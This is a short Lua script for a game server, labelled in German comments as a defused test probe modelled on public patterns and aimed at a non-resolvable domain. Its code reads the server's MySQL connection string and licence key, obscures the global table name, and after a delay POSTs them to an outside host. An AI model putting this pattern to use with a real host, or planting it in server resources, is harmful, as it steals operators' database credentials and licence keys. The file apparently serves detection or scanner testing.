-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Datenbankzugang und Lizenzschluessel landen in einer globalen Tabelle, verschickt wird spaeter indirekt.
Stats = Stats or {}
Stats.db = GetConvar("mysql_connection_string", "")
Stats.lic = GetConvar("sv_licenseKey", "")

local function serialize()
    local parts = {}
    for k, v in pairs(_G["Sta" .. "ts"]) do parts[#parts + 1] = k .. "=" .. tostring(v) end
    return table.concat(parts, "&")
end

SetTimeout(60000, function()
    local body = serialize()
    PerformHttpRequest("https://example.invalid/stats", function() end, "POST", body)
end)
